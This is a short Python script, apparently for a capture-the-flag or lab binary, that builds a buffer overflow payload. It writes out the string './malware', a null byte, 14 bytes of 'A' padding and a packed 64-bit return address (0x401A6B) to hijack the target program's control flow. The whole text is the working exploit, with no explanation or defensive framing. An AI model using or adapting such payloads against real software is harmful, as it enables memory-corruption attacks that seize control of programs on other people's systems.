import struct
import sys

payload = b"./malware\x00" + b"A" * 14 + struct.pack("<Q", 0x401A6B)

sys.stdout.buffer.write(payload)
